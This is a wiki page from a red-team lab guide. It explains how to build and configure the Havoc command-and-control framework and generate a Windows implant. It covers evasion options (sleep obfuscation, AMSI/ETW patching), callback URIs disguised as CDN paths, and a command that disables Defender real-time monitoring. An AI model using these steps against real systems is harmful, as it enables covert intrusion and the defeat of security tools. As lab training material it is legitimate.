<!-- markdownlint-disable -->

# 📡 Havoc

[[Home]] > Havoc

> Modern open-source C2 framework with a Qt GUI client and evasion-focused C demons. Built by Paul Ungur (5pider). The default redStack configuration ships the source ready to compile on first use; the build runs in ~20 minutes and is the only one-time manual step in the C2 stack.

**On this page:** Considerations · Configuration · Initial Beacon · Troubleshooting · See Also.

| At a glance |  |
|--|--|
| **Hostname** | `havoc` (private VPC only) |
| **Client access** | Guacamole > **Havoc Desktop (VNC)** > XFCE > Katana client |
| **Teamserver port** | 40056 (TLS gRPC, internal only) |
| **Operator login** | `admin` / lab password (renamed from default `operator` in redStack) |
| **URI prefix** | `/edge/cache/assets/` (full path preserved on forward, not stripped) |
| **First-deploy build time** | 15-25 minutes (Go + Qt5 from source) |
| **Time to first beacon (after build)** | ~5 minutes |
| **Full docs** | [havocframework.com/docs](https://havocframework.com/docs) |

> [!NOTE]
> About Havoc: a teamserver-and-client architecture similar to Cobalt Strike. Demons (Havoc's term for implants) are written in C and include indirect syscalls and sleep obfuscation, popular for practicing modern evasion techniques. The Katana client is Qt-based and runs on the Havoc host inside an XFCE4 desktop session; operators access it via Guacamole VNC, no local install needed.

---

<details open>
<summary>

## • Considerations

</summary>

### - When Havoc is the right pick

- **Evasion-focused work:** Havoc demons are stronger than Apollo / Sliver against modern Defender out of the box. Indirect syscalls, sleep obfuscation, and configurable injection chains. If you're practicing AV/EDR evasion, this is the C2 to reach for first.
- **Cobalt-Strike-like idiom:** If you've used Cobalt Strike, Havoc's Katana GUI feels familiar. Listener / Payload / Sessions / Tasking layout maps directly. Often used as a Cobalt replacement in non-licensed contexts.
- **Single-operator visual workflow:** The GUI is responsive, the demon listing is clean, the tasking pane is well-designed. Comfortable for a single operator running an engagement end-to-end.
- **C-based payload work:** If you're writing custom BOFs (Beacon Object Files) or shellcode-loader extensions, Havoc supports them via its module system. Mythic supports BOFs too (via Apollo) but Havoc's flow is more direct.

### - When to skip Havoc

- **Multi-operator at scale:** Havoc supports multiple operators via the teamserver but there's no UI for callback assignment, no per-operator audit trail, no shared file browser. For 5+ operator engagements, Mythic's tasking model wins.
- **CLI-only environments:** Havoc REQUIRES the GUI for any meaningful work. There's a `havoc-client` CLI but it's a thin wrapper. If you can't run the Katana client (over VNC or natively), use Sliver instead.
- **Quick demos / training:** The 15-25 min first-deploy build is the longest phase in redStack provisioning. For a workshop where you want a beacon in 5 minutes, lean Mythic.
- **Budget-constrained deploy:** Havoc compiles from source on first boot; needs t3.medium minimum. Smaller instance types fail or take an hour.

### - Sizing tradeoffs

Default `t3.medium` (2 vCPU, 4 GB RAM, 30 GB disk):

- The minimum that compiles cleanly. The Qt5 build hits memory hard.
- After build, runtime is light. The teamserver is a single Go binary; VNC + XFCE add ~500 MB resident.
- If first-deploy build takes > 30 min, bump to `t3.large` and re-run `~/build_havoc.sh`. The build is incremental so re-runs are faster.

Disk: 30 GB for the source tree, build artifacts, Go cache, and demon outputs. Tight after multiple demon generations; periodic `rm /home/admin/Desktop/demon.*.exe` keeps disk healthy.

### - What ships pre-installed

| Component | Where |
|-----------|-------|
| Havoc source | `/opt/Havoc/` (cloned at boot, not built) |
| Build script | `/home/admin/build_havoc.sh` (run once after deploy) |
| Build log | `/home/admin/havoc_build.log` |
| systemd unit | `/etc/systemd/system/havoc.service` (enabled but waiting for binary) |
| Profile YAML | `/opt/Havoc/profiles/default.yaotl` (operator user, host, port) |
| TigerVNC + XFCE4 | Pre-configured for the operator desktop session |
| Havoc client launcher | Desktop icon on the XFCE session, also `havoc-client` on PATH after build |

### - Operations model

Two layers of state:

1. **Teamserver state** in `/opt/Havoc/teamserver/data/teamserver.db` (BoltDB). Holds operators, listeners, demon metadata, tasking history.
2. **Demon binaries** in `/home/admin/Desktop/demon.*.exe`. Generated on demand; not auto-cleaned.

A `terraform destroy` wipes both. A `systemctl restart havoc` preserves the DB. The `teamserver.db` is the file to delete if state is corrupted (see Troubleshooting).

### - URI prefix preservation

Unique to Havoc among the C2s in this lab: the redirector **does NOT strip** Havoc's `/edge/cache/assets/` prefix before forwarding. Reason: Havoc's listener validates the full URI against the URIs configured in the listener profile. If the prefix is stripped, the listener returns 404 because the path no longer matches.

Compare:

- Mythic: redirector strips `/cdn/media/stream/`, forwards `/update` to Mythic. Mythic listener accepts because Mythic doesn't validate URIs against a configured list.
- Sliver: redirector strips `/cloud/storage/objects/`, forwards `/...` to Sliver. Same.
- Havoc: redirector PRESERVES `/edge/cache/assets/`, forwards full path to Havoc. Havoc listener accepts because the path matches its configured Uris list.

This is configured in `terraform/setup_scripts/redirector_setup.sh` via different `RewriteRule` patterns per backend.

</details>

---

<details open>
<summary>

## • Configuration

</summary>

### - What runs where

```
havoc (Debian 12) [t3.medium, EBS gp3 30 GB]
├── /opt/Havoc/                              Havoc source / install root
│   ├── teamserver                           Compiled teamserver binary (created by build script)
│   ├── havoc-client                         Compiled Qt client binary (created by build script)
│   ├── teamserver/data/teamserver.db        BoltDB state
│   └── profiles/default.yaotl               Teamserver profile (operator, host, port, listener defaults)
├── /home/admin/build_havoc.sh               One-time build script
├── /home/admin/havoc_build.log              Build output log
├── /home/admin/Desktop/                     Generated demon binaries land here (XFCE desktop)
├── /etc/systemd/system/havoc.service        Teamserver systemd unit
└── /etc/systemd/system/havoc-vnc.service    TigerVNC for the XFCE desktop
```

### - Profile YAML (`/opt/Havoc/profiles/default.yaotl`)

Key sections:

```yaml
Teamserver {
    Host  = "0.0.0.0"
    Port  = 40056
    Build {
        Compiler64 = "x86_64-w64-mingw32-gcc"
        Compiler32 = "i686-w64-mingw32-gcc"
        Nasm       = "nasm"
    }
}

Operators {
    user "admin" {
        Password = "<lab-password>"
    }
}

Listeners {
    ...
}
```

The redStack setup script writes this profile at boot with the lab password injected. Edit if you want additional operators or different defaults.

After profile changes:

```bash
sudo systemctl restart havoc
```

### - Adding more operators

Edit `/opt/Havoc/profiles/default.yaotl`, add another `user "name" { Password = "..." }` block under `Operators`, then restart the teamserver.

```yaml
Operators {
    user "admin" {
        Password = "<lab-password>"
    }
    user "alice" {
        Password = "alice-password"
    }
}
```

Each operator can connect simultaneously to `localhost:40056` from the Havoc desktop session, or remotely via SSH tunnel + their own Katana client.

### - Build script details

`/home/admin/build_havoc.sh` does:

1. Clone Havoc source if not already at `/opt/Havoc` (idempotent).
2. Run `make ts-build` to compile the teamserver (Go).
3. Run `make client-build` to compile the Katana client (Qt5 + Go).
4. Copy binaries into PATH.
5. Start the `havoc.service` systemd unit.

Total: 15-25 minutes wall-clock on `t3.medium`. The Qt5 compile dominates. Safe to re-run if interrupted; incremental rebuilds are minutes not 25 minutes.

### - Listener customization

The Havoc Katana client is the canonical way to manage listeners. CLI alternatives are limited.

In the GUI: **View > Listeners > Add**. Key fields:

- **Payload**: Http (the only redStack-supported transport without redirector changes)
- **Hosts**: callback addresses baked into the demon (your domain or redirector public IP)
- **Host (Bind)**: which interface the listener binds on (0.0.0.0 = all)
- **PortBind**: internal port the listener binds (80 in redStack)
- **PortConn**: external port the demon dials (80; redirector terminates SSL on 443)
- **Uris**: list of URI paths the demon will use for check-ins (must start with `/edge/cache/assets/` for redStack routing)
- **Headers**: list of HTTP headers the demon sends (must include `X-Request-ID: <token>`)
- **UserAgent**: User-Agent header the demon uses
- **Sleep / Jitter**: callback timing
- **Killdate**: hard cutoff after which the demon stops checking in (good for engagement scoping)

### - Demon generation options

Via **Attack > Payloads**:

| Option | What |
|--------|------|
| **Listener** | Which listener the demon talks to |
| **Arch** | x64 / x86 |
| **Format** | Windows Exe / Windows Service / Windows DLL / Reflective DLL / Shellcode (raw + xored) |
| **Sleep technique** | WaitForSingleObjectEx / Ekko / FOLIAGE / Zilean (sleep obfuscation methods) |
| **Spawn64 / Spawn32** | Sacrificial processes for fork-and-run injection (REQUIRED, no defaults) |
| **Indirect syscall** | On/Off |
| **AMSI / ETW patch** | On/Off |
| **PROC injection** | Process injection target / technique |

The Spawn64/Spawn32 fields trip up everyone the first time. Defaults to recommend: `C:\Windows\System32\notepad.exe` (x64), `C:\Windows\SysWOW64\notepad.exe` (x86).

### - Resetting between sessions

```bash
# Stop teamserver
sudo systemctl stop havoc

# Wipe state
sudo rm /opt/Havoc/teamserver/data/teamserver.db
sudo rm -f /home/admin/Desktop/demon.*.exe

# Restart (teamserver creates a fresh DB on boot)
sudo systemctl start havoc
```

A `terraform destroy` wipes the EBS volume entirely, so a fresh deploy starts with no Havoc state.

### - Connecting Katana remotely (without VNC)

If you want to run Katana on your laptop instead of via the lab desktop:

1. Build the client locally for your platform (clone Havoc source, `make client-build`).
2. SSH tunnel the teamserver port to your laptop:

   ```bash
   ssh -i rs-rsa-key.pem -L 40056:havoc:40056 admin@<GUAC_PUBLIC_IP>
   ```

3. Connect Katana to `localhost:40056`, user `admin`, lab password.

Tradeoff: native Katana on your laptop has zero VNC latency (much smoother). But you maintain a Qt5 build environment locally.

</details>

---

<details open>
<summary>

## • Initial Beacon

</summary>

The walkthrough to confirm Havoc is wired correctly. Assumes [[Verify|04-Verify]] is complete and the [[Redirector|09-Redirector]] cert step is done (open mode).

### - Step 1: Build Havoc (One-Time Per Deploy)

Connect via Guacamole > **Havoc (SSH)**:

```bash
~/build_havoc.sh
```

Walk away for 15-25 minutes. The script logs to `~/havoc_build.log`; tail it from another shell if you want to watch progress:

```bash
tail -f ~/havoc_build.log
```

Build complete when you see:

```
===== Havoc Build Complete ...
```

The teamserver starts automatically at the end of the script.

> **[GIF PLACEHOLDER]:** Time-lapse terminal recording of `~/build_havoc.sh` from start to "Build Complete" line, compressed from 20 min real time into ~30 seconds.

**Checkpoint:** Build finished, no errors at the end of the log.

### - Step 2: Verify the Teamserver

```bash
sudo systemctl status havoc
```

Expected: `active (running)` with port 40056 listening:

```bash
sudo ss -tlnp | grep 40056
```

If status shows `failed` or repeatedly restarting, see Troubleshooting > Teamserver Crashes.

**Checkpoint:** Teamserver listening on port 40056.

### - Step 3: Open the Desktop and Connect Katana

In Guacamole, click **Havoc Desktop (VNC)**. The XFCE4 desktop loads (~5 seconds).

Double-click the **Havoc Client** icon on the desktop. If prompted that the file is not executable, click **Mark Executable** and double-click again.

In the login dialog:

| Field | Value |
| ----- | ----- |
| Name | `admin` (free-form label, doesn't have to match Username) |
| Host | `localhost` |
| Port | `40056` |
| Username | `admin` |
| Password | `<lab-password>` from `terraform output deployment_info` |

Click **Connect**. The Katana client opens with the Sessions tab visible (empty initially).

> **[IMAGE PLACEHOLDER]:** Screenshot of the Havoc Katana client connected, showing the empty Sessions tab and "Connected to localhost" in the status bar.

**Checkpoint:** Katana connected to teamserver.

### - Step 4: Create the Listener

In the menu bar: **View > Listeners > Add**.

| Field | Value |
| ----- | ----- |
| Payload | `Http` |
| Name | `redstack-http` (anything you want) |
| Hosts | `yourdomain.tld` (open mode) or `<REDIR_PUBLIC_IP>` (closed mode), then click **Add** |
| Host (Bind) | `0.0.0.0` |
| PortBind | `80` |
| PortConn | `80` |
| Uris | `/edge/cache/assets/update`, then click **Add**. Add more if desired (all must start with `/edge/cache/assets/`) |
| Headers | `X-Request-ID: <token>`, then click **Add** (no quotes around the token) |
| UserAgent | leave default |

Click **Save**.

> **[IMAGE PLACEHOLDER]:** Screenshot of the Havoc listener creation dialog with all fields populated. Useful as a "fill these fields exactly" reference.

**Checkpoint:** Listener appears in the Listeners view, status shows running.

### - Step 5: Generate the Demon

> [!CAUTION]
> Spawn64 and Spawn32 fields are REQUIRED. Empty values cause silent build failure.

Menu: **Attack > Payloads**.

1. **Listener:** select `redstack-http`.
2. **Arch:** `x64`.
3. **Format:** `Windows Exe`.
4. **Injection > Spawn64:** `C:\Windows\System32\notepad.exe`
5. **Injection > Spawn32:** `C:\Windows\SysWOW64\notepad.exe`
6. **Sleep technique:** `Ekko` (good evasion default) or leave default.
7. Click **Generate**.

The demon is saved to `/home/admin/Desktop/demon.x64.exe`.

**Checkpoint:** `demon.x64.exe` exists on the Havoc desktop.

### - Step 6: Transfer and Execute on Windows

From PowerShell on the Windows workstation:

```powershell
scp admin@havoc:/home/admin/Desktop/demon.x64.exe C:\Users\Administrator\Desktop\
```

Authenticate with the lab password. Hostname `havoc` resolves via the local hosts file.

Execute the demon. A new session appears in the Havoc Sessions tab within ~10 seconds.

> **[IMAGE PLACEHOLDER]:** Screenshot of the Havoc Sessions tab showing the freshly-arrived `windows` demon row populated with Arch / User / Last beacon time.

**Checkpoint:** First Havoc demon registered.

### - Step 7: Confirm the Full Path

Right-click the demon row in the Sessions tab > **Interact**. A console pane opens at the bottom. Run:

```
shell whoami
```

Expected: `windows\administrator`.

Tail the redirector access log:

```bash
ssh admin@redirector
sudo tail -f /var/log/apache2/redirector-ssl-access.log
```

Look for GET/POST requests to `/edge/cache/assets/update` (or whichever URI you configured in the listener). Note the path is preserved (not stripped) for Havoc, unlike Mythic / Sliver.

**Checkpoint:** Lab is fully operational for Havoc. With all three C2s now operational, re-run the redirector test:

```bash
sudo /home/admin/test_redirector.sh
```

All three entries under **Testing direct backend connectivity** should show `OK`.

> **[IMAGE PLACEHOLDER]:** Screenshot of `test_redirector.sh` output with Mythic / Sliver / Havoc all `OK`. The "lab fully operational" milestone screenshot.

</details>

---

<details open>
<summary>

## • Troubleshooting

</summary>

### - Build script fails partway through

Check `~/havoc_build.log` for the failing step:

```bash
grep -E 'error|fail|FAIL' ~/havoc_build.log
```

Most common failures:

- **Out of memory during Qt5 client compile:** `make: *** [Makefile:nn: client-build] Killed`. Bump instance to `t3.large` in tfvars and re-apply, then re-run `~/build_havoc.sh`. The build is incremental so the second run is faster.
- **Go module download fails:** Network blip during `go mod download`. Re-run the script; idempotent.
- **mingw / gcc missing:** Cloud-init may not have finished installing build deps. Wait 5 min after `terraform apply` before running build.

### - Teamserver crashes immediately on start

```bash
sudo journalctl -u havoc -n 50
```

Common cause: corrupted `teamserver.db` from an interrupted previous run.

```bash
sudo systemctl stop havoc
sudo rm /opt/Havoc/teamserver/data/teamserver.db
sudo systemctl start havoc
```

This is destructive (loses all state) but fast. The teamserver creates a fresh DB on next start.

### - Katana client won't connect to teamserver

Three checks:

1. **Teamserver is up:** From the Havoc SSH session: `sudo ss -tlnp | grep 40056`. Should show the binary listening.
2. **Username matches profile:** Default in redStack is `admin`. If you used `operator` from older docs, that user no longer exists; the profile was updated in iteration 1.
3. **Password matches:** From `/opt/Havoc/profiles/default.yaotl`: `grep -A1 'user "admin"' /opt/Havoc/profiles/default.yaotl`. Should show your lab password.

### - Demon doesn't call back

In order:

1. **Listener is running:** Listeners tab > listener row > Status column shows running.
2. **URI starts with `/edge/cache/assets/`:** This prefix must match what's in the redirector's Apache config. The full path is preserved on forward, so the demon's URI must match what the listener expects.
3. **Header includes `X-Request-ID: <token>`:** Token comes from `terraform output deployment_info`. Mismatch = decoy page from redirector.
4. **Defender / AV:** Even Havoc's evasion-friendly demon trips Defender on Windows Server 2022. Re-disable Defender if you re-enabled it (`Set-MpPreference -DisableRealtimeMonitoring $true`).
5. **Demon process actually launched:** Run from cmd: `demon.x64.exe`. If it exits silently, check Spawn64/Spawn32 paths exist (they should; both notepad copies ship with Server 2022).

See [[Troubleshooting|18-Troubleshooting]] > Agent Won't Callback for the universal checklist.

### - VNC desktop is black after connecting

TigerVNC sometimes loses the X session if the host was rebooted. From SSH:

```bash
sudo systemctl restart havoc-vnc.service
```

Reconnect the VNC connection in Guacamole.

### - Katana client is laggy over Guacamole VNC

Two causes:

1. **Network round-trip time:** If you're in EU and the lab is `us-east-1`, every keystroke goes browser > HTTPS > guac > VNC > Havoc desktop. Latency adds up. Consider deploying to a closer AWS region.
2. **Guacamole VNC default codec is text-friendly, not graphics-friendly:** Open the Guacamole connection settings and try the "raw" or "tight" encoding for graphics-heavy work like Katana.

For sustained Katana work, the SSH-tunnel-and-native-client option in the Configuration section is significantly smoother.

### - `havoc-client` command not found in terminal

The build script copies `havoc-client` to PATH. If missing:

```bash
sudo cp /opt/Havoc/havoc /usr/local/bin/havoc-client
sudo chmod +x /usr/local/bin/havoc-client
```

(The binary is named `havoc` in the source tree but conventionally invoked as `havoc-client`.)

### - Demon binary owned by root, can't `scp`

The Havoc generation runs from the Katana client, which runs as the desktop user (admin). Generated binaries should already be owned by admin. If they're root-owned (rare):

```bash
sudo chown admin:admin /home/admin/Desktop/demon.*.exe
```

### - Teamserver port 40056 reachable from outside the VPC

It shouldn't be. The Havoc SG only allows port 40056 from the local SG (so Katana running on the same host can connect). If you see it accessible from elsewhere, audit:

```bash
aws ec2 describe-security-groups --filters "Name=tag:Hostname,Values=havoc" --query 'SecurityGroups[*].IpPermissions'
```

</details>

---

## • See Also

- [[Mythic|10-Mythic]], [[Sliver|11-Sliver]] for the other C2 walkthroughs in this lab
- [[Redirector|09-Redirector]] for the security model that gates traffic before it reaches Havoc (and why Havoc's URI prefix is preserved instead of stripped)
- [[Lab Architecture|05-Lab-Architecture]] for how Havoc sits in the topology
- [[Windows|13-Windows]] for the operator workstation that executes the generated demon
- [[Troubleshooting|18-Troubleshooting]] for broader lab issues

---

← **Previous:** [[Redirector|09-Redirector]]
